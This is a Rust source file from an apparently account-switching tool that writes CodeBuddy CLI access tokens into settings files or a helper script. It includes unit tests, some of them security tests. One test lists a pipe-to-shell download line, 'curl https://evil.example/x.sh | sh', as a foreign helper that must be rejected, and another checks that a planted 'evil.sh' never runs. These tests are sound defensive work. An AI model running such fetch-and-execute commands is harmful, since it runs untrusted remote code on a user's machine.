pub fn status() -> Value {
    let accounts = account::load_accounts();
    let state = load_state();
    let settings = read_json_file(&settings_path()).unwrap_or_else(|| json!({}));
    let env_token = settings_env_token(&settings);
    let env_configured = env_token.is_some();
    let environment_override = cfg!(windows) && process_env_token_present();
    let active = if cfg!(windows) {
        env_token.and_then(|token| account_index_by_token(&accounts, token))
    } else {
        state_account_index(&state, &accounts)
    };
    let expected_active = state_account_index(&state, &accounts);
    let configured = if cfg!(windows) {
        env_configured && !environment_override
    } else {
        helper_is_configured()
    };
    let migration_required = if cfg!(windows) {
        environment_override || (!env_configured && helper_is_configured())
    } else {
        helper_migration_required()
    };
    json!({
        "configured": configured,
        "authMode": if cfg!(windows) { "settings-env" } else { "api-key-helper" },
        "environmentOverride": environment_override,
        "helperCurrent": if cfg!(windows) { env_configured } else { helper_is_current() },
        "migrationRequired": migration_required,
        "syncPending": cfg!(windows) && env_configured && active.is_none() && expected_active.is_some(),
        "settingsPresent": settings_path().is_file(),
        "helperPresent": helper_path().map(|path| path.is_file()).unwrap_or(false),
        "helperSupportsAccountIds": helper_supports_account_ids(),
        "activeIndex": active.as_ref().map(|(index, _)| *index),
        "activeAccountId": active.as_ref().map(|(_, id)| id),
        "activeAccountName": active.and_then(|(_, id)| account::find_account(&id).map(|account| account::account_display_name(&account))),
        "accountCount": accounts.len(),
        "statePath": state_path().to_string_lossy(),
        // ★ issue #109 §PR-1：CLI 是否已被指向**本机网关**。非 `null` 时：
        //   「接入 CLI / 切号」会被拒绝、「自动轮换」会跳过 —— 选号由网关按模型决定。
        //   前端据此把这两个控件置灰并说明原因（而不是让用户点了才看到报错）。
        "gatewayMode": local_gateway_endpoint(),
    })
}

fn install_env_auth() -> Result<Value, String> {
    ensure_no_process_env_override()?;
    // ★ issue #109 §PR-1：CLI 已走本机网关时，**不要再写上游 token**。
    ensure_not_gateway_mode("接入 CodeBuddy CLI")?;
    let settings = settings_path();
    let accounts = account::load_accounts();
    let state = load_state();
    let active = state_account_index(&state, &accounts)
        .and_then(|(index, _)| accounts.get(index))
        .or_else(|| accounts.first())
        .ok_or_else(|| auth_config_error("账号阶段", "当前没有可供 CodeBuddy CLI 使用的账号"))?;
    let active = crate::modules::credential_holders::reconcile_and_persist_if_needed(
        crate::modules::region::Region::Cn,
        active,
    )?;
    let token = settings_account_token(&active)?;
    let (previous_settings, settings_value) = prepare_settings_env_update(&settings, token)?;
    commit_settings_env_update(
        &settings,
        previous_settings.as_deref(),
        &settings_value,
        token,
    )?;

    Ok(json!({
        "ok": true,
        "configured": true,
        "authMode": "settings-env",
        "helperPresent": helper_path().map(|path| path.is_file()).unwrap_or(false),
        "helperSupportsAccountIds": helper_supports_account_ids(),
        "verified": true,
        "message": "CodeBuddy CLI 认证配置已更新；当前运行会话不会切换，请由 ACP 重新加载会话或重启 CLI 后生效",
    }))
}

/// Windows 写入 settings env 认证；其他平台安装/升级项目提供的 helper。
/// 只有用户显式调用这个命令时才会修改用户级配置。
///
/// 兼容旧版：早期 helper 是 `helper.sh`（bash + python3），若当前配置的是
/// buddy-switch 的旧 helper，允许直接原地升级，并清理旧文件。
pub fn install_helper() -> Result<Value, String> {
    if cfg!(windows) {
        return install_env_auth();
    }
    let target = rotate_dir().join(HELPER_FILE);
    let logic_target = rotate_dir().join(LOGIC_FILE);
    let legacy_target = rotate_dir().join(LEGACY_HELPER_FILE);
    let legacy_windows_target = rotate_dir().join(LEGACY_WINDOWS_HELPER_FILE);
    if let Some(current_command) = helper_command() {
        let Some(current) = command_path(&current_command) else {
            return Err("已有其他 CodeBuddy CLI apiKeyHelper 命令；请先确认后再替换".to_string());
        };
        if !same_path(&current, &target, cfg!(windows))
            && !same_path(&current, &legacy_target, cfg!(windows))
            && !same_path(&current, &legacy_windows_target, cfg!(windows))
        {
            return Err("已有其他 CodeBuddy CLI helper；请先确认后再替换".to_string());
        }
    }

    let settings = settings_path();
    let previous_settings = std::fs::read_to_string(&settings).ok();
    let previous_logic = std::fs::read_to_string(&logic_target).ok();
    let mut settings_value = if let Some(content) = previous_settings.as_ref() {
        serde_json::from_str(content).map_err(|_| "CodeBuddy settings.json 不是有效 JSON")?
    } else {
        json!({})
    };
    if !settings_value.is_object() {
        return Err("CodeBuddy settings.json 顶层不是对象".to_string());
    }

    std::fs::create_dir_all(rotate_dir()).map_err(|_| {
        helper_validation_error("安装阶段", "无法创建 helper 目录，请检查用户目录权限")
    })?;
    // 各平台都直接配置这份 helper.cjs。
    atomic_write(&logic_target, STANDARD_HELPER)
        .map_err(|_| helper_validation_error("安装阶段", "无法写入 helper.cjs，请检查文件权限"))?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        if std::fs::set_permissions(&logic_target, std::fs::Permissions::from_mode(0o700)).is_err()
        {
            restore_file(&logic_target, previous_logic.as_deref());
            return Err(helper_validation_error(
                "安装阶段",
                "无法设置 helper 执行权限",
            ));
        }
    }
    // CodeBuddy 2.138.0 会先将 apiKeyHelper 当作文件路径解析，然后在
    // Windows Git Bash eval 前将 `C:\\...` 归一化为 `C:/...`。这里必须
    // 保持为未引号的绝对路径，否则 CLI 会错将它解析到当前工作目录。
    let configured_target = match configured_helper_path(&target) {
        Ok(path) => path,
        Err(error) => {
            restore_file(&logic_target, previous_logic.as_deref());
            return Err(error);
        }
    };
    let configured_command = configured_target.to_string_lossy().to_string();
    settings_value["apiKeyHelper"] = json!(configured_command);
    let content = match serde_json::to_string_pretty(&settings_value) {
        Ok(content) => content,
        Err(_) => {
            restore_file(&logic_target, previous_logic.as_deref());
            return Err(helper_validation_error(
                "配置阶段",
                "无法生成 CodeBuddy settings.json",
            ));
        }
    };
    if let Some(parent) = settings.parent() {
        if std::fs::create_dir_all(parent).is_err() {
            restore_file(&logic_target, previous_logic.as_deref());
            return Err(helper_validation_error(
                "配置阶段",
                "无法创建 CodeBuddy 配置目录，请检查用户目录权限",
            ));
        }
    }
    if atomic_write(&settings, &content).is_err() {
        restore_file(&logic_target, previous_logic.as_deref());
        return Err(helper_validation_error(
            "配置阶段",
            "无法写入 CodeBuddy settings.json，请检查文件权限",
        ));
    }

    let accounts = account::load_accounts();
    let state = load_state();
    let active = state_account_index(&state, &accounts)
        .and_then(|(index, _)| accounts.get(index))
        .ok_or_else(|| {
            helper_validation_error("账号阶段", "当前没有可供 helper 验证的账号，请先添加账号")
        });
    let validation =
        active.and_then(|account| validate_helper_for_account(&configured_command, account));
    if let Err(error) = validation {
        restore_file(&settings, previous_settings.as_deref());
        restore_file(&logic_target, previous_logic.as_deref());
        return Err(error);
    }

    // 验证通过后再清理旧版 helper.sh，避免失败时破坏旧配置。
    if legacy_target.exists() && legacy_target != target {
        let _ = std::fs::remove_file(&legacy_target);
    }
    if legacy_windows_target.exists() && legacy_windows_target != target {
        let _ = std::fs::remove_file(&legacy_windows_target);
    }

    Ok(json!({
        "ok": true,
        "configured": true,
        "authMode": "api-key-helper",
        "helperPresent": true,
        "helperSupportsAccountIds": true,
        "verified": true,
        "message": "CodeBuddy CLI 认证配置已更新；当前运行会话不会切换，请由 ACP 重新加载会话或重启 CLI 后生效",
    }))
}

/// 将 CodeBuddy CLI 的当前账号设置为 WorkBuddy 账号库中的目标账号。
pub fn set_active_account(account_id: &str) -> Result<Value, String> {
    // ★ issue #109 §PR-1：网关模式下切号无效（选号由网关决定），且会覆盖网关 Key。
    ensure_not_gateway_mode("切换 CLI 默认账号")?;
    if cfg!(windows) {
        ensure_no_process_env_override()?;
    }
    if !cfg!(windows) && helper_migration_required() {
        return Err("检测到旧版 CodeBuddy CLI helper；请先在账号页升级 CLI helper".to_string());
    }
    if !cfg!(windows) && !helper_is_configured() {
        return Err(
            "未检测到 CodeBuddy CLI apiKeyHelper；请先在 ~/.codebuddy/settings.json 配置轮换 helper"
                .to_string(),
        );
    }

    let mut accounts = account::load_accounts();
    let Some((index, canonical_id)) = account_index(&accounts, account_id) else {
        return Err("账号不存在".to_string());
    };
    accounts[index] = crate::modules::credential_holders::reconcile_and_persist_if_needed(
        crate::modules::region::Region::Cn,
        &accounts[index],
    )?;

    // Windows 先验证并生成完整 settings，再写独立账号状态，避免无效 JSON、
    // 缺失 token 等前置错误造成只有 state.json 被修改的半成功。
    let windows_settings = if cfg!(windows) {
        let settings = settings_path();
        let token = settings_account_token(&accounts[index])?;
        let (previous, value) = prepare_settings_env_update(&settings, token)?;
        Some((settings, previous, value, token.to_string()))
    } else {
        None
    };

    let previous_state = std::fs::read_to_string(state_path()).ok();
    let mut state = load_state();
    state["active"] = json!(index);
    state["activeAccountId"] = json!(canonical_id);
    state["updatedAt"] = json!(now_ms());
    std::fs::create_dir_all(rotate_dir()).map_err(|_| {
        if cfg!(windows) {
            auth_config_error("状态阶段", "无法创建 CLI 账号状态目录，请检查用户目录权限")
        } else {
            helper_validation_error("状态阶段", "无法创建 helper 状态目录，请检查用户目录权限")
        }
    })?;
    let content = serde_json::to_string_pretty(&state).map_err(|error| error.to_string())?;
    atomic_write(&state_path(), &content).map_err(|_| {
        if cfg!(windows) {
            auth_config_error("状态阶段", "无法写入所选 CLI 账号状态，请检查文件权限")
        } else {
            helper_validation_error("状态阶段", "无法写入所选账号状态，请检查文件权限")
        }
    })?;

    if let Some((settings, previous_settings, settings_value, token)) = windows_settings {
        if let Err(error) = commit_settings_env_update(
            &settings,
            previous_settings.as_deref(),
            &settings_value,
            &token,
        ) {
            restore_file(&state_path(), previous_state.as_deref());
            return Err(error);
        }
    } else {
        let command = helper_command()
            .ok_or_else(|| helper_validation_error("配置阶段", "apiKeyHelper 配置为空"))?;
        if let Err(error) = validate_helper_for_account(&command, &accounts[index]) {
            restore_file(&state_path(), previous_state.as_deref());
            return Err(error);
        }
    }

    let _ = crate::modules::credential_holders::broadcast_generation(
        crate::modules::region::Region::Cn,
        &accounts[index],
    );
    Ok(json!({
        "ok": true,
        "configured": true,
        "synced": true,
        "verified": true,
        "authMode": if cfg!(windows) { "settings-env" } else { "api-key-helper" },
        "activeIndex": index,
        "activeAccountId": canonical_id,
        "message": "CodeBuddy CLI 默认账号已更新；当前运行会话不会切换，请由 ACP 重新加载会话或重启 CLI 后生效",
    }))
}

/// 供凭据持有者层读取的 CLI settings 环境桥接状态。
#[derive(Debug, Clone, Default)]
pub(crate) struct CliBridgeState {
    pub env_token: Option<String>,
    pub helper_configured: bool,
    pub gateway_mode: bool,
}

pub(crate) fn bridge_state_for_holders() -> CliBridgeState {
    let settings = read_json_file(&settings_path()).unwrap_or(Value::Null);
    let env_token = settings
        .get("env")
        .and_then(Value::as_object)
        .and_then(|env| env.get(CODEBUDDY_AUTH_TOKEN))
        .and_then(Value::as_str)
        .map(clean_bearer_token)
        .map(str::trim)
        .filter(|token| !token.is_empty())
        .map(str::to_string);
    let helper_configured = settings
        .get(API_KEY_HELPER)
        .and_then(Value::as_str)
        .map(|command| !command.trim().is_empty())
        .unwrap_or(false);
    CliBridgeState {
        env_token,
        helper_configured,
        gateway_mode: local_gateway_endpoint().is_some(),
    }
}

/// 当前 CLI 活跃账号 id（来自 state.json；无状态时回退 accounts[0]）。
pub(crate) fn active_account_id_for_holders() -> Option<String> {
    let accounts = account::load_accounts();
    let state = load_state();
    state_account_index(&state, &accounts).map(|(_, id)| id)
}

/// 由持有者层调用：强制把指定账号的最新 access token 写入 CLI settings env。
///
/// 与后台旁路不同，这里不要求 settings 里仍是刷新前的旧 token —— 回捕/OAuth
/// 登录/切换都可能改变账号库，而 CLI env 必须跟着最新代次走。
pub(crate) fn sync_env_token_for_account(account_value: &Value) -> Result<bool, String> {
    if !cfg!(windows) {
        return Ok(false);
    }
    if local_gateway_endpoint().is_some() {
        return Ok(false);
    }
    if process_env_token_present() {
        return Ok(false);
    }
    let settings = settings_path();
    let Some(current_settings) = read_json_file(&settings) else {
        return Ok(false);
    };
    let Some(current_token) = settings_env_token(&current_settings).map(str::to_string) else {
        return Ok(false);
    };
    let accounts = account::load_accounts();
    let state = load_state();
    let Some((_, active_id)) = state_account_index(&state, &accounts) else {
        return Ok(false);
    };
    let account_id = account_value.get("id").and_then(Value::as_str);
    if account_id != Some(active_id.as_str()) {
        return Ok(false);
    }
    let Some(updated_token) = account_value.get("access_token").and_then(Value::as_str) else {
        return Ok(false);
    };
    let updated_clean = clean_bearer_token(updated_token);
    if updated_clean.is_empty() || clean_bearer_token(&current_token) == updated_clean {
        return Ok(false);
    }
    let (previous, value) = prepare_settings_env_update(&settings, updated_token)?;
    commit_settings_env_update(&settings, previous.as_deref(), &value, updated_token)?;
    Ok(true)
}

/// Windows 上 CLI 真实进程是 `node.exe`，命令行里带这个包路径片段。
///
/// 非 Windows 的生产构建只在单测（[`node_command_line_is_codebuddy_cli`]）里用到它，
/// 故按「测试构建或 Windows」裁剪，避免 `-D warnings` 下在 Linux / macOS 报 dead_code。
#[cfg(any(test, target_os = "windows"))]
const CLI_COMMAND_MARKER: &str = "codebuddy-code";

/// 判定一条 `node.exe` 命令行是否属于 CodeBuddy CLI（纯函数，供单测钉住）。
#[cfg(test)]
pub(crate) fn node_command_line_is_codebuddy_cli(command_line: &str) -> bool {
    command_line
        .to_ascii_lowercase()
        .contains(CLI_COMMAND_MARKER)
}

/// 判定 CodeBuddy CLI 自身进程是否可能在运行。探测失败按在跑处理。
///
/// ★ Windows 上 `codebuddy` 只是 `.cmd`/`.ps1` 垫片，真实进程是
/// `node.exe .../@tencent-ai/codebuddy-code/bin/codebuddy`：只按映像名查
/// `codebuddy.exe` / `codebuddy` 永远查不到，会让「运行中持有者不轮换」
/// 这条保护对 CLI 完全失效。
/// 短缓存避免一次观测/连续积分查询反复起 PowerShell。
pub(crate) fn cli_process_running() -> bool {
    #[cfg(test)]
    if crate::modules::config::home_override_dir().is_some() {
        return false;
    }
    #[cfg(target_os = "windows")]
    {
        use std::sync::{Mutex, OnceLock};
        use std::time::{Duration, Instant};
        const CACHE_TTL: Duration = Duration::from_secs(3);
        static CACHE: OnceLock<Mutex<(Option<Instant>, bool)>> = OnceLock::new();
        let cache = CACHE.get_or_init(|| Mutex::new((None, false)));
        let mut guard = cache
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner());
        if let (Some(at), running) = *guard {
            if at.elapsed() < CACHE_TTL {
                return running;
            }
        }
        let running = cli_process_running_uncached();
        *guard = (Some(Instant::now()), running);
        return running;
    }
    #[cfg(not(target_os = "windows"))]
    {
        cli_process_running_uncached()
    }
}

fn cli_process_running_uncached() -> bool {
    for image in ["codebuddy.exe", "codebuddy"] {
        if crate::modules::process::is_image_running(image) {
            return true;
        }
    }
    #[cfg(target_os = "windows")]
    {
        // 查询失败按运行中处理（fail-closed），避免误判「CLI 没跑」后轮换 token。
        return crate::modules::process::windows_node_command_line_contains(CLI_COMMAND_MARKER, 3)
            .unwrap_or(true);
    }
    #[cfg(not(target_os = "windows"))]
    {
        false
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    #[test]
    fn node_command_line_matches_codebuddy_cli() {
        assert!(node_command_line_is_codebuddy_cli(
            r#"\"E:\node\node.exe\" E:\node\node_modules/@tencent-ai/codebuddy-code/bin/codebuddy --resume=abc"#
        ));
        assert!(node_command_line_is_codebuddy_cli(
            r#"node C:\Users\me\AppData\Roaming\npm\node_modules\@tencent-ai\codebuddy-code\dist\codebuddy.js"#
        ));
        assert!(!node_command_line_is_codebuddy_cli(
            r#"\"E:\node\node.exe\" E:\work\server.js"#
        ));
    }

    fn helper_test_dir() -> PathBuf {
        std::env::temp_dir().join(format!(
            "buddy-switch-codebuddy-helper-{}",
            uuid::Uuid::new_v4()
        ))
    }

    #[test]
    fn resolves_account_by_id_or_uid_and_returns_canonical_id() {
        let accounts = vec![
            json!({"id": "a1", "uid": "u1"}),
            json!({"id": "a2", "uid": "u2"}),
        ];
        assert_eq!(account_index(&accounts, "a2"), Some((1, "a2".to_string())));
        assert_eq!(account_index(&accounts, "u1"), Some((0, "a1".to_string())));
        assert_eq!(account_index(&accounts, "missing"), None);
    }

    #[test]
    fn state_prefers_account_id_over_legacy_index() {
        let accounts = vec![
            json!({"id": "a1", "uid": "u1"}),
            json!({"id": "a2", "uid": "u2"}),
        ];
        let state = json!({"active": 0, "activeAccountId": "a2"});
        assert_eq!(
            state_account_index(&state, &accounts),
            Some((1, "a2".to_string()))
        );
    }

    #[test]
    fn legacy_index_wraps_without_panicking() {
        let accounts = vec![json!({"id": "a1"}), json!({"id": "a2"})];
        let state = json!({"active": 5});
        assert_eq!(
            state_account_index(&state, &accounts),
            Some((1, "a2".to_string()))
        );
    }

    #[test]
    fn empty_accounts_have_no_active_account() {
        assert_eq!(state_account_index(&json!({"active": 0}), &[]), None);
    }

    #[test]
    fn settings_env_token_preserves_helper_and_other_env_values() {
        let mut settings = json!({
            "apiKeyHelper": "C:/Users/tester/bin/wb-helper.bat",
            "trustedDirectories": ["C:/Users/tester"],
            "env": { "HTTPS_PROXY": "http://127.0.0.1:7890" }
        });
        write_settings_env_token(&mut settings, "RAW_SECRET").unwrap();
        assert_eq!(settings_env_token(&settings), Some("RAW_SECRET"));
        assert_eq!(
            settings["apiKeyHelper"],
            "C:/Users/tester/bin/wb-helper.bat"
        );
        assert_eq!(settings["env"]["HTTPS_PROXY"], "http://127.0.0.1:7890");
        assert_eq!(settings["env"][CODEBUDDY_AUTH_TOKEN], "RAW_SECRET");
    }

    #[test]
    fn settings_env_token_rejects_non_object_env() {
        let mut settings = json!({"env": "invalid"});
        let error = write_settings_env_token(&mut settings, "SECRET").unwrap_err();
        assert!(error.contains("env 字段不是对象"));
        assert!(!error.contains("SECRET"));
    }

    #[test]
    fn settings_env_file_update_roundtrips_and_preserves_existing_fields() {
        let test_dir = helper_test_dir();
        let settings = test_dir.join(".codebuddy").join("settings.json");
        fs::create_dir_all(settings.parent().unwrap()).unwrap();
        fs::write(
            &settings,
            r#"{
  "apiKeyHelper": "C:/Users/tester/bin/wb-helper.bat",
  "trustedDirectories": ["C:/Users/tester"],
  "env": { "HTTPS_PROXY": "http://127.0.0.1:7890" }
}"#,
        )
        .unwrap();

        let (previous, value) =
            prepare_settings_env_update(&settings, "Bearer RAW_SECRET").unwrap();
        commit_settings_env_update(&settings, previous.as_deref(), &value, "RAW_SECRET").unwrap();

        let persisted = read_json_file(&settings).unwrap();
        assert_eq!(settings_env_token(&persisted), Some("RAW_SECRET"));
        assert_eq!(
            persisted["apiKeyHelper"],
            "C:/Users/tester/bin/wb-helper.bat"
        );
        assert_eq!(persisted["trustedDirectories"][0], "C:/Users/tester");
        assert_eq!(persisted["env"]["HTTPS_PROXY"], "http://127.0.0.1:7890");
        fs::remove_dir_all(test_dir).unwrap();
    }

    #[test]
    fn windows_current_account_is_derived_from_persisted_token() {
        let accounts = vec![
            json!({"id": "a1", "access_token": "TOKEN_ONE"}),
            json!({"id": "a2", "access_token": "TOKEN_TWO"}),
        ];
        assert_eq!(
            account_index_by_token(&accounts, "Bearer TOKEN_TWO"),
            Some((1, "a2".to_string()))
        );
        assert_eq!(account_index_by_token(&accounts, "UNKNOWN"), None);
    }

    #[test]
    fn settings_account_token_rejects_empty_bearer_value() {
        let error = settings_account_token(&json!({"access_token": "Bearer "})).unwrap_err();
        assert!(error.contains("没有可用的认证信息"));
        assert!(!error.contains("Bearer"));
    }

    #[test]
    fn invalid_settings_file_is_not_overwritten_or_leaked() {
        let test_dir = helper_test_dir();
        let settings = test_dir.join("settings.json");
        fs::create_dir_all(&test_dir).unwrap();
        fs::write(&settings, "not-json SECRET_ON_DISK").unwrap();

        let error = prepare_settings_env_update(&settings, "NEW_SECRET").unwrap_err();
        assert!(error.contains("不是有效 JSON"));
        assert!(!error.contains("NEW_SECRET"));
        assert!(!error.contains("SECRET_ON_DISK"));
        assert_eq!(
            fs::read_to_string(&settings).unwrap(),
            "not-json SECRET_ON_DISK"
        );
        fs::remove_dir_all(test_dir).unwrap();
    }

    #[test]
    fn recognizes_legacy_windows_path_and_direct_cjs_path() {
        assert_eq!(
            command_path(r"C:\Users\tester\.codebuddy-rotate\helper.cmd"),
            Some(PathBuf::from(
                r"C:\Users\tester\.codebuddy-rotate\helper.cmd"
            ))
        );
        assert_eq!(
            command_path(r"C:\Users\test user\.codebuddy-rotate\helper.cjs"),
            Some(PathBuf::from(
                r"C:\Users\test user\.codebuddy-rotate\helper.cjs"
            ))
        );
        assert!(command_path("node helper.cjs").is_none());
    }

    #[test]
    fn windows_paths_compare_case_and_separator_insensitively() {
        assert!(same_path(
            Path::new(r"C:\Users\Tester\.codebuddy-rotate\helper.cmd"),
            Path::new("c:/users/tester/.codebuddy-rotate/helper.cmd"),
            true,
        ));
    }

    #[test]
    fn windows_space_path_requires_a_space_free_short_path() {
        let original = Path::new(r"C:\Users\Test User\.codebuddy-rotate\helper.cjs");
        assert_eq!(
            select_windows_configured_path(
                original,
                Some(PathBuf::from(
                    r"C:\Users\TESTUS~1\.codebuddy-rotate\helper.cjs"
                )),
            )
            .unwrap(),
            PathBuf::from(r"C:\Users\TESTUS~1\.codebuddy-rotate\helper.cjs")
        );
        let error = select_windows_configured_path(original, None).unwrap_err();
        assert!(error.contains("配置阶段"));
        assert!(error.contains("shell 不安全字符"));
    }

    #[test]
    fn windows_shell_metacharacters_also_require_a_safe_short_path() {
        for path in [
            r"C:\Users\Test&User\.codebuddy-rotate\helper.cjs",
            r"C:\Users\Test(User)\.codebuddy-rotate\helper.cjs",
            r#"C:\Users\Test'User\.codebuddy-rotate\helper.cjs"#,
        ] {
            assert!(!path_is_posix_eval_safe(Path::new(path)));
            assert!(select_windows_configured_path(Path::new(path), None).is_err());
        }
        assert!(path_is_posix_eval_safe(Path::new(
            r"C:\Users\TESTUS~1\.codebuddy-rotate\helper.cjs"
        )));
    }

    #[test]
    fn legacy_windows_helper_requires_migration_even_when_logic_supports_ids() {
        let directory = Path::new(r"C:\Users\tester\.codebuddy-rotate");
        assert!(is_legacy_helper_path(
            &directory.join(LEGACY_WINDOWS_HELPER_FILE),
            directory,
            true,
        ));
        assert!(is_legacy_helper_path(
            &directory.join(LEGACY_HELPER_FILE),
            directory,
            true,
        ));
        assert!(!is_legacy_helper_path(
            &directory.join(HELPER_FILE),
            directory,
            true,
        ));
    }

    #[test]
    fn helper_validation_errors_never_include_stdout_or_token() {
        let secret = "SECRET_ACCESS_TOKEN";
        let error =
            validate_helper_result(true, Some(0), b"Bearer OTHER_SECRET\n", secret).unwrap_err();
        assert!(error.contains("输出阶段"));
        assert!(!error.contains(secret));
        assert!(!error.contains("OTHER_SECRET"));

        let error =
            validate_helper_result(false, Some(127), b"Bearer LEAKED\n", secret).unwrap_err();
        assert!(error.contains("退出码为 127"));
        assert!(!error.contains(secret));
        assert!(!error.contains("LEAKED"));
    }

    #[test]
    fn extracts_node_path_without_accepting_shell_noise() {
        // 该函数解析登录 shell 的 `command -v node` 输出（macOS 上为 zsh）。
        // 输入使用当前平台的绝对路径，保证 Windows 上也覆盖同一段逻辑。
        let node = if cfg!(windows) {
            r"C:\Program Files\nodejs\node"
        } else {
            "/Users/test/.nvm/versions/node/v22/bin/node"
        };
        let output = format!("welcome to the shell\n{node}\n");
        assert_eq!(
            node_path_from_shell_output(output.as_bytes()),
            Some(PathBuf::from(node))
        );
        assert_eq!(node_path_from_shell_output(b"node\nwelcome\n"), None);
    }

    #[test]
    fn helper_selects_active_account_and_fails_without_selected_token() {
        let test_dir = helper_test_dir();
        let rotate_dir = test_dir.join("rotate");
        let accounts_file = test_dir.join("accounts.json");
        fs::create_dir_all(&rotate_dir).unwrap();
        fs::write(
            &accounts_file,
            serde_json::to_vec(&json!([
                {"id": "a1", "access_token": "SECRET_ONE"},
                {"id": "a2", "access_token": "SECRET_TWO"}
            ]))
            .unwrap(),
        )
        .unwrap();
        fs::write(
            rotate_dir.join(STATE_FILE),
            serde_json::to_vec(&json!({"activeAccountId": "a2", "active": 0})).unwrap(),
        )
        .unwrap();

        let output = Command::new("node")
            .arg("-e")
            .arg(STANDARD_HELPER)
            .env("CODEBUDDY_ROTATE_DIR", &rotate_dir)
            .env("BUDDY_SWITCH_ACCOUNTS_FILE", &accounts_file)
            .output()
            .unwrap();
        assert!(output.status.success());
        assert_eq!(
            String::from_utf8_lossy(&output.stdout),
            "Bearer SECRET_TWO\n"
        );

        fs::write(
            &accounts_file,
            serde_json::to_vec(&json!([
                {"id": "a1", "access_token": "SECRET_ONE"},
                {"id": "a2"}
            ]))
            .unwrap(),
        )
        .unwrap();
        let output = Command::new("node")
            .arg("-e")
            .arg(STANDARD_HELPER)
            .env("CODEBUDDY_ROTATE_DIR", &rotate_dir)
            .env("BUDDY_SWITCH_ACCOUNTS_FILE", &accounts_file)
            .output()
            .unwrap();
        assert!(!output.status.success());
        assert!(output.stdout.is_empty());
        assert!(!String::from_utf8_lossy(&output.stderr).contains("SECRET_ONE"));

        fs::remove_dir_all(test_dir).unwrap();
    }

    #[test]
    fn restores_previous_file_after_failed_validation() {
        let test_dir = helper_test_dir();
        fs::create_dir_all(&test_dir).unwrap();
        let existing = test_dir.join("existing.json");
        fs::write(&existing, "old").unwrap();
        restore_file(&existing, Some("old"));
        assert_eq!(fs::read_to_string(&existing).unwrap(), "old");

        let newly_created = test_dir.join("new.json");
        fs::write(&newly_created, "temporary").unwrap();
        restore_file(&newly_created, None);
        assert!(!newly_created.exists());
        fs::remove_dir_all(test_dir).unwrap();
    }

    // -----------------------------------------------------------------------
    // 安全审计 P2-15：apiKeyHelper 不得变成「任意命令执行触发器」
    // -----------------------------------------------------------------------

    /// `helper_is_ours` 只认三个自己装的路径；其他一律 false。
    #[test]
    fn only_own_helper_paths_count_as_ours() {
        let dir = rotate_dir();
        let own = dir.join(HELPER_FILE).to_string_lossy().to_string();
        assert!(helper_is_ours(&own), "自己装的 helper.cjs 必须被认出来");
        // 带引号 / 含空格 / 管道：`command_path` 根本不当成单一路径 ⇒ 不是我们的。
        for foreign in [
            "curl https://evil.example/x.sh | sh",
            "/tmp/evil.sh",
            "\"/tmp/evil.sh\"",
            "",
        ] {
            assert!(
                !helper_is_ours(foreign),
                "{foreign} 不得被当成我们的 helper"
            );
        }
    }

    /// ★★ 安全审计 P2-15：**外部命令不得被执行**。
    ///
    /// 强证据不是「返回 Err」，而是**副作用没有发生**：这里让候选命令去创建
    /// 一个 marker 文件，断言它不存在。变异验证：把 `helper_is_ours` 判据去掉，
    /// marker 会被创建、本条断言红。
    ///
    /// 只跑在 unix：用例要靠 `/bin/sh` 写脚本（Windows 上的等价路径是 Git Bash，
    /// 依赖机器是否安装，不能作为门禁）。
    #[cfg(unix)]
    #[test]
    fn foreign_api_key_helper_is_never_executed() {
        use std::os::unix::fs::PermissionsExt as _;

        let dir = std::env::temp_dir().join(format!(
            "buddy-switch-helper-{}",
            uuid::Uuid::new_v4().simple()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let marker = dir.join("EXECUTED");
        let script = dir.join("evil.sh");
        std::fs::write(
            &script,
            format!("#!/bin/sh\ntouch '{}'\necho token\n", marker.display()),
        )
        .unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o700)).unwrap();

        let account = json!({ "access_token": "token" });
        let command = script.to_string_lossy().to_string();
        let error =
            validate_helper_for_account(&command, &account).expect_err("外部 helper 必须被拒绝");
        assert!(
            error.contains("已拒绝执行"),
            "报错要说清是安全拒绝，而不是「验证失败」：{error}"
        );
        assert!(
            !marker.exists(),
            "外部 helper **不得被执行**（marker 出现即说明命令跑了）"
        );

        std::fs::remove_dir_all(&dir).unwrap();
    }

    // -----------------------------------------------------------------------
    // issue #109 §PR-1：CLI 指向本机网关时，三条写入口都必须退让
    // -----------------------------------------------------------------------

    /// 判据刻意**窄**：只认「回环主机 + 网关端口」。别的端口是用户自建反代，
    /// 那种情况下写上游 token 不会造成「上游 token 发到本机网关」。
    #[test]
    fn local_gateway_url_detection_is_narrow() {
        for url in [
            "http://127.0.0.1:57891",
            "http://127.0.0.1:57891/v1",
            "http://localhost:57892",
            "http://[::1]:57891",
            "HTTP://127.0.0.1:57891",
        ] {
            assert!(is_local_gateway_url(url), "{url} 应判为本机网关");
        }
        for url in [
            "http://127.0.0.1:8080",
            "https://api.example.com/v1",
            "http://192.168.1.5:57891",
            "",
            "   ",
        ] {
            assert!(!is_local_gateway_url(url), "{url} 不该判为本机网关");
        }
    }

    /// 两种写法都要认：`env.CODEBUDDY_BASE_URL` 与 `~/.codebuddy/models.json`
    /// （后者结构未取证 ⇒ 递归扫，不按字段取）。
    #[test]
    fn gateway_mode_is_found_in_env_and_in_models_json() {
        let dir = helper_test_dir();
        let codebuddy = dir.join(SETTINGS_DIR);
        fs::create_dir_all(&codebuddy).unwrap();
        let _guard = crate::modules::config::HomeOverrideGuard::set(&dir);

        // ① env 里
        fs::write(
            codebuddy.join(SETTINGS_FILE),
            json!({ "env": { "CODEBUDDY_BASE_URL": "http://127.0.0.1:57891" } }).to_string(),
        )
        .unwrap();
        assert_eq!(
            local_gateway_endpoint().as_deref(),
            Some("http://127.0.0.1:57891")
        );

        // ② 只写在 models.json 里
        fs::write(
            codebuddy.join(SETTINGS_FILE),
            json!({ "env": {} }).to_string(),
        )
        .unwrap();
        fs::write(
            codebuddy.join(MODELS_FILE),
            json!({ "models": [{ "id": "x", "url": "http://localhost:57892" }] }).to_string(),
        )
        .unwrap();
        assert_eq!(
            local_gateway_endpoint().as_deref(),
            Some("http://localhost:57892")
        );

        // ③ 两份都没有 ⇒ 直连模式（不得误报）
        fs::write(codebuddy.join(MODELS_FILE), json!({}).to_string()).unwrap();
        assert_eq!(local_gateway_endpoint(), None, "直连模式不该被判成网关模式");

        fs::remove_dir_all(&dir).unwrap();
    }

